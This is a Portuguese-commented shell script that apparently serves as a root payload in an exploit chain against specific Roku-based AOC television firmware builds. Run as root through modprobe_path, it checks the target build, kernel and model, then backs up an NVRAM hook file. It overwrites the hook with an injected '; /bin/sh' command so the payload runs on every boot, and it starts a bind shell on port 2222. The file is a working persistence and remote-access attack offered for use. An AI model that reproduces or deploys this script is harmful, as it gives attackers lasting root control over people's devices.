#!/bin/sh
# x.sh - copiado para /tmp/x pelo boot.sh; o kernel executa como root via
# modprobe_path. Valida o alvo, faz backup do hook original uma unica vez,
# reinstala o hook no NVRAM e sobe o rootagent (bindsh 2222).
PATH=/bin:/sbin:/usr/bin:/usr/sbin
BASE=/nvram/miragem/rootpersist
HOOK=/nvram/SharedObjectNumPages
BACKUP=$BASE/SharedObjectNumPages.orig
ABSENT=$BASE/SharedObjectNumPages.absent
LOG=/tmp/aggpersist-boot.log
say() { printf '[%s] %s\n' "$(date '+%H:%M:%S' 2>/dev/null || echo '?')" "$*" >> "$LOG" 2>/dev/null; }

TARGET_ID=""
TARGET_BUILD=""
TARGET_MODEL_NUM=""
TARGET_MODEL_NAME=""
TARGET_KERNEL="3.10.108-grsec-rt122"
TARGET_KERNEL_BUILD=""

target_detect() {
    bi=$(cat /etc/build-info 2>/dev/null | tr -d '\r\n')
    ver=$(cat /proc/version 2>/dev/null | tr -d '\r\n')
    set -- $(pcedit -q rokumodel odmmodel 2>/dev/null | tr -d '\r')
    mn="${1:-}"
    md="${2:-}"
    case "$bi" in
        AGG.34E02402A|AGG.34E02402A_*)
            TARGET_ID="aoc8309x-15.3.4.2402"
            TARGET_BUILD="AGG.34E02402A"
            TARGET_MODEL_NUM="8309X"
            TARGET_MODEL_NAME="43S5195"
            TARGET_KERNEL_BUILD="Thu Jun 25 21:06:41 UTC 2026"
            ;;
        AGH.04E00853A|AGH.04E00853A_*)
            TARGET_ID="aoc8308x-16.0.4.853"
            TARGET_BUILD="AGH.04E00853A"
            TARGET_MODEL_NUM="8308X"
            TARGET_MODEL_NAME="32S5195"
            TARGET_KERNEL_BUILD="Sun Oct 25 05:12:40 UTC 2026"
            ;;
        *)
            say "x.sh target fail: build desconhecida '${bi:-ausente}' (modelo=${mn:-?}/${md:-?})"
            return 1
            ;;
    esac
    case "$ver" in
        *"$TARGET_KERNEL"*"$TARGET_KERNEL_BUILD"*) : ;;
        *)
            say "x.sh target fail: kernel divergente para $TARGET_BUILD"
            return 1
            ;;
    esac
    if [ "$mn" != "$TARGET_MODEL_NUM" ] || [ "$md" != "$TARGET_MODEL_NAME" ]; then
        say "x.sh target fail: modelo divergente para $TARGET_BUILD (esperado $TARGET_MODEL_NUM/$TARGET_MODEL_NAME, lido ${mn:-?}/${md:-?})"
        return 1
    fi
    return 0
}

restore_hook_backup() {
    if [ -f "$BACKUP" ]; then
        cat "$BACKUP" > "$HOOK" 2>/dev/null && chmod 644 "$HOOK" 2>/dev/null
        chown app:app "$HOOK" 2>/dev/null || true
        sync
        say "x.sh rollback: $HOOK restaurado de $BACKUP"
    elif [ -f "$ABSENT" ]; then
        rm -f "$HOOK" && sync
        say "x.sh rollback: $HOOK removido (original ausente)"
    fi
}

backup_hook_once() {
    if [ ! -f "$HOOK" ]; then
        [ -f "$ABSENT" ] || : > "$ABSENT"
        chmod 644 "$ABSENT" 2>/dev/null || true
        chown app:app "$ABSENT" 2>/dev/null || true
        return 0
    fi
    if [ -f "$BACKUP" ]; then return 0; fi
    if grep -q 'rootpersist/boot.sh' "$HOOK" 2>/dev/null; then
        say "x.sh backup: hook atual ja e o nosso; sem backup original conhecido"
        return 0
    fi
    if cp -p "$HOOK" "$BACKUP" 2>/dev/null; then
        chmod 644 "$BACKUP" 2>/dev/null || true
        chown app:app "$BACKUP" 2>/dev/null || true
        say "x.sh backup: $HOOK -> $BACKUP"
    else
        say "x.sh backup: falha ao copiar hook"
    fi
}

if [ "$(id -u)" != "0" ]; then
    say "x.sh: uid != 0; abort"
    exit 1
fi
if ! mkdir /tmp/agg_root_lock 2>/dev/null; then exit 0; fi
if ! target_detect; then
    say "x.sh abortado: alvo invalido/desconhecido"
    restore_hook_backup
    exit 1
fi
say "x.sh target ok id=$TARGET_ID build=$TARGET_BUILD model=$TARGET_MODEL_NUM/$TARGET_MODEL_NAME"
backup_hook_once

TMP="$HOOK.tmp.$$"
if printf '%s\n' '; /bin/sh /nvram/miragem/rootpersist/boot.sh' > "$TMP" 2>/dev/null; then
    chmod 644 "$TMP" 2>/dev/null || true
    chown app:app "$TMP" 2>/dev/null || true
    mv -f "$TMP" "$HOOK" 2>/dev/null || cp -f "$TMP" "$HOOK"
    rm -f "$TMP" 2>/dev/null
    chmod 644 "$HOOK" 2>/dev/null || true
    chown app:app "$HOOK" 2>/dev/null || true
    sync
else
    rm -f "$TMP" 2>/dev/null
    say "x.sh falha gravando hook $HOOK"
fi

cp /tmp/appx/rootagent_clean /tmp/appx/ra6
chmod 755 /tmp/appx/ra6
/tmp/appx/ra6 bindsh 2222 >/dev/null 2>&1 &
